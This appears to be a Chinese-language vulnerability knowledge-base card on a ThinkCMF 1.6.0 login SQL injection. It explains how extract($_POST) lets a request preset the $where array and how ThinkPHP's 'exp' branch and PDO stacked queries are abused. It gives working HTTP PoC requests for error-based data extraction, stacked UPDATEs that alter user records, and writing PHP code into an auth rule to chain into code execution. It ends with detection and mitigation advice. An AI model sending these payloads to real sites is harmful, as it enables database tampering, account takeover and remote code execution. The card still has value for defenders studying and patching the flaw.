---
id: web-generic-sqli-thinkcmf16-login-extract-post-where-exp-stacked-update
title: ThinkCMF 1.6.0 前台 dologin：extract($_POST) 任意变量注册预置 $where 数组，ThinkPHP 3.2 where() 数组 exp 分支表达式注入，PDO 堆叠多语句 UPDATE 任意表
type: scenario
domain: web
path: web/generic/sqli
technique: thinkcmf16-extract-post-where-exp-stacked-update
affected_versions: ThinkCMF 1.6.0
tags:
- php
- sqli
- thinkcmf
- thinkphp
- extract
- variable-overwrite
- where-expression
- stacked-query
- pdo
- error-based
- updatexml
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1395
  verified_at: '2026-12-19T20:54:18+08:00'
  notes: 已对照原文与图 01/02/03/06/07/15/16 核对：dologin 的 extract($_POST) 变量覆盖、where exp 报错回显 ~root@localhost、堆叠 update sp_users 与 sp_auth_rule condition、sp_password 拼接公式、id=30 对应 portal/adminpage/add 均一致；affected_versions ThinkCMF 1.6.0 来自原文标题“某cmf 1.6.0版本”及源码路径，保留；dedup top 候选均 related 非同一链。
url: /docs/web/generic/sqli/web-generic-sqli-thinkcmf16-login-extract-post-where-exp-stacked-update/
draft: false
kb_aliases:
- ThinkCMF 1.6.0 前台 SQL 注入
- dologin extract $_POST 注入
- where[id][0]=exp
- extract 变量覆盖 $where 数组
- ThinkPHP where exp 堆叠多语句
- dologin 登录注入
---

## 一句话结论

ThinkCMF 1.6.0 前台登录 `LoginController::dologin` 先执行 `extract($_POST)` 把任意 POST 字段注册为同名变量，随后才拼 `$where['user_login']=$username` 并调用 `M('Users')->where($where)->find()`：攻击者在 POST 中直接提交 `where[id][0]=exp&where[id][1]=...(SQL)` 即可预置整个 `$where` 数组（代码里的赋值只是再补一个键），进入 ThinkPHP 3.2 where() 数组的 `exp` 分支被原样拼进 SQL；配合 PDO 默认允许堆叠多语句，可在 `exp` 值里用 `;update ...` 执行任意 UPDATE/INSERT（报错注入回显、直接改库都成立）。

## 原理

- **入口代码**（application\User\Controller\LoginController.class.php `dologin`）：先校验验证码与 `validate($rules)->create()`，然后 `extract($_POST);`；接着 `if(strpos($username,"@")>0){$where['user_email']=$username;}else{$where['user_login']=$username;}`，最后 `$users_model=M('Users'); $result=$users_model->where($where)->find();`。
- **extract 变量覆盖**：`extract($_POST)` 把 POST 数组的每个键值对注册为当前作用域变量。POST 提交 `where[id][0]=exp&where[id][1]=...` 时 `$where` 先被注册为攻击者的数组；后面的 `$where['user_login']=$username` 只是往这个数组里追加一个键，攻击者预置的 `id` 键仍在，于是 `where($where)` 收到的 attacker 数组整体可控。
- **where 数组 exp 分支**：ThinkPHP 3.2 的 `where($array)` 对 `$key => array($op, $val)` 形态按 `$op` 分派；`$op='exp'` 分支把 `$val` 原样拼进 WHERE（`id ` 后直接接表达式），不做引号/转义，等价于在 WHERE 中任意写 SQL 表达式。
- **堆叠多语句**：ThinkPHP 3 系列默认 PDO 驱动，该注入不走参数绑定，拼好的 SQL 直接交给 PDO 执行；MySQL PDO 在默认（模拟预处理）配置下允许多语句，`$val` 中 `in (1);update ... where id=1#` 的第二条 update 会被执行；末尾 `#` 注释掉框架补上的右括号/尾随条件。
- **验证码门**：`dologin` 开头 `sp_check_verify_code()` 校验图形验证码，真实利用需带有效验证码（批量脚本要打码或复用验证码）。
- **同源密码拼接**：`sp_password($pw,$pre)` = `substr(md5($pre),0,12).md5($pw).substr(md5($pre),-4,4)`（表前缀 md5 前 12 位 + 密码 md5 + 表前缀 md5 后 4 位）；知道表前缀即可把库内 hash 拆出中间 32 位 md5(密码) 去碰撞，但有堆叠 UPDATE 时可直接改哈希/改邮箱，无需破解。

## 触发条件

- ThinkCMF 1.6.0 前台登录接口（`g=user&m=login&a=dologin`）可访问，且逻辑含 `extract($_POST)`。
- PHP 能解析 `where[id][0]=exp` 这种数组参数（默认成立）。
- 需通过图形验证码 `verify` 校验。
- ThinkPHP 3.2 使用 PDO 且允许多语句（默认成立；若关闭多语句，只能退化为报错/盲注/联合注入）。

## 利用步骤

1. 取登录页验证码，POST `g=user&m=login&a=dologin`：`username=admin&password=任意&verify=<验证码>&terms=1&where[id][0]=exp&where[id][1]=in (1) and updatexml(1,concat(0x7e,user(),0),1)`；响应出现 `SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~root@localhost'`，说明 exp 表达式注入成立（报错注入回显）。
2. 堆叠改库验证：`where[id][1]=in (1);update sp_users set user_email='hack@qq.com' where id=1#` → 响应“密码错误!”但 `sp_users` 行已被改（证明 PDO 多语句可执行）。
3. 可改管理员密码 hash、改 user_email，或新增/授权低权限用户。
4. 写权限规则 condition（收尾）：`where[id][1]=in (1);update sp_auth_rule set condition='1);phpinfo();die();//' where id=30#`（id=30 为 `portal/adminpage/add` 规则）。
5. 用低权限用户登录后台并访问 `/index.php?g=Portal&m=AdminPage&a=add`，触发 eval 执行（见关联卡）。

## PoC

```http
POST /index.php?g=user&m=login&a=dologin HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 126

username=admin&password=1234&verify=9286&terms=1&where[id][0]=exp&where[id][1]=in (1) and updatexml(1,concat(0x7e,user(),0),1)
```

```text
响应: SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~root@localhost'
```

```http
POST /index.php?g=user&m=login&a=dologin HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password=1234&verify=3344&terms=1&where[id][0]=exp&where[id][1]=in (1);update sp_users set user_email='hack@qq.com' where id=1#
```

```http
POST /index.php?g=user&m=login&a=dologin HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password=1234&verify=6871&terms=1&where[id][0]=exp&where[id][1]=in (1);update sp_auth_rule set condition='1);phpinfo();die();//' where id=30#
```

## 变体与关联

- **变体**：`where` 数组的键与操作符可换成 ThinkPHP 3.2 支持的其它形态（不同列、`_string` 等特殊键）；报错回显被关时改用时间盲注/union；`$where` 覆盖同理可用于任意 `extract($_POST)+where($where)` 的登录/查询入口。
- **关联**：ThinkPHP where 数组 exp 注入机制见 `web-generic-sqli-thinkphp32-where-array-operator-unanchored-injection`、`web-generic-sqli-thinkphp3-array-exp-union-blacklist-bypass`、`web-generic-sqli-thinkcmfx-edit-post-bind-updatexml-injection`（同框架同 sink，不同入口/版本）；`extract($_POST)` 变量覆盖见多张 extract 卡。
- **关联**：本注入写 `sp_auth_rule.condition` 后触发的 eval 代码执行见 `web-php-rce-thinkcmf-iauth-condition-eval-auth-rule-sqli-write`。
- **边界**：验证码需先过；若代码在 extract 前已 unset `$where`、或已移除 extract/extract 用 `EXTR_SKIP`、或 PDO 禁多语句，则堆叠 UPDATE 不成立。

## 检测与防御

- 禁止 `extract($_POST)`/`extract($_REQUEST)`；显式取值 + 字段白名单，变量初始化置前。
- 所有 SQL 参数化；不要将请求数组直接传给 `where()`，对 where 数组的键与操作符做白名单；升级 ThinkPHP 并关闭 PDO 多语句（`PDO::MYSQL_ATTR_MULTI_STATEMENTS=false`）。
- 验证码只防自动化，不能修复注入。
- 检测：登录 POST 出现 `where[`、`exp`、`updatexml`、`;update` 等数组参数；数据库对 `sp_auth_rule`/`sp_users` 的异常 UPDATE；对参数名带 `[id][0]` 形态的请求告警。
